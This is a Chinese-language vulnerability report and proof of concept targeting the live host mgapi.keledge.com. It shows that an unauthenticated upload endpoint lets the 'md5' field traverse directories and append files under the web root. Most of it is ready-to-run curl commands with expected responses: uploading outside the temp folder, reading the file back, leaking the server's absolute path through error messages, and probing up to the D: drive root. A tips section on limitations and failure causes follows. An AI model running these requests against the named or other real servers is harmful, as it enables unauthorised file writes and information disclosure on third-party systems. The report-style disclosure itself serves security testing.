# mgapi.keledge.com /Content/ImportByFragmentUpload md5 字段路径穿越 + 无鉴权任意文件追加写

## 前置条件
- 无需任何账号/登录态/token/Cookie，直连 https://mgapi.keledge.com（必要时 --resolve mgapi.keledge.com:443:<IP>）。
- 目标为 ASP.NET Core 静态服务，落盘目录 wwwroot\online-tempimport\，应用根 D:\wuhan\wuhangligong\。

## 落盘公式（由报错泄露确证）
```
base = D:\wuhan\wuhangligong\wwwroot\online-tempimport\
目录 = base + md5
文件 = base + md5 + "\" + md5 + ".bin"
```
即 md5 同时被用作目录名与文件名，固定追加 `.bin` 后缀、以追加模式写。md5 中的 `../` 可穿越出 online-tempimport，1~2 级到达 wwwroot 根可被静态服务直读，3 级到达 D:\ 根撞系统 ACL 被拒。

## 复现

### 步骤1：无鉴权上传，md5 含 ../ 到达应用层
```bash
curl -sk 'https://mgapi.keledge.com/Content/ImportByFragmentUpload' \
  -F 'md5=../esc_<ts>.txt' \
  -F 'file=@esc.bin;filename=e.bin' \
  -F 'currentFragment=0' \
  -F 'fragmentCount=1' \
  -F 'providerExternalId=p' \
  -F 'isAllUpdateMode=false'
```
预期：
```
HTTP 200 {"Success":true,"Code":200,"Description":"文件标识为../esc_<ts>.txt正在合成，当前第0片"}
```

### 步骤2：回读验证穿越到 wwwroot 根
```bash
curl -sk 'https://mgapi.keledge.com/esc_<ts>.txt.bin'
```
预期：
```
HTTP 200, body=ESC_<ts>（原文件内容）
```

### 步骤3：泄露完整落盘路径（md5 带子目录）
```bash
curl -sk 'https://mgapi.keledge.com/Content/ImportByFragmentUpload' \
  -F 'md5=x/web.config' -F 'file=@f.bin' \
  -F 'currentFragment=0' -F 'fragmentCount=1' -F 'providerExternalId=p' -F 'isAllUpdateMode=false'
```
预期报错：
```
HTTP 200 {"Success":false,"Description":"Could not find a part of the path 'D:\wuhan\wuhangligong\wwwroot\online-tempimport\x\web.config\x\web.config.bin'"}
```
确证公式 base+md5+"\"+md5+".bin"。

### 步骤4：3级穿越顶到 D:\ 根（被系统 ACL 拦截）
```bash
curl -sk 'https://mgapi.keledge.com/Content/ImportByFragmentUpload' \
  -F 'md5=../../../dp_<ts>.txt' -F 'file=@f.bin' \
  -F 'currentFragment=0' -F 'fragmentCount=1' -F 'providerExternalId=p' -F 'isAllUpdateMode=false'
```
预期：
```
HTTP 200 {"Success":false,"Code":21,"Description":"Access to the path 'D:\dp_<ts>.txt.bin' is denied."}
```
说明访问控制验证范围可超出 wwwroot，仅被系统 ACL 拦截。

## 判据汇总
| 探测 | 回显 | 结论 |
|---|---|---|
| md5=../esc_<ts>.txt | Success:true | 无鉴权上传成功，../ 透传到应用层 |
| GET /esc_<ts>.txt.bin | 200 回显内容 | 穿越到 wwwroot 根并可 web 直读 |
| md5=x/web.config | 报错泄露完整路径 | .bin 硬编码后缀 + 路径拼接公式 |
| md5=../../../dp_<ts>.txt | Code 21 Access denied | 3级穿越顶到 D:\ 根被系统 ACL 拦 |

## 局限 / 失败常见原因
1. `.bin` 后缀硬编码，无法直接落地 .aspx/.cshtml 等可执行扩展名（ASP.NET Core 静态服务也不解析 .bin）。
2. 追加模式写（File.AppendAllText），不会覆盖已有文件内容。
3. 穿越层级以 base=wwwroot\online-tempimport 为基准：1~2 级 ../ 可落到 wwwroot 根；3 级到达盘符根被 Windows ACL 拒绝。
4. md5 里若带子目录（如 x/web.config），会先 Directory.CreateDirectory 建目录再拼文件名，目录不存在时报 "Could not find a part of the path" 并回显完整绝对路径（可作为路径泄露 oracle）。
5. 若目标反代/网关先做了 ../ 归一化或 md5 白名单校验，则穿越不生效——命中判据是 Success:true 且回读 .bin 返回原内容。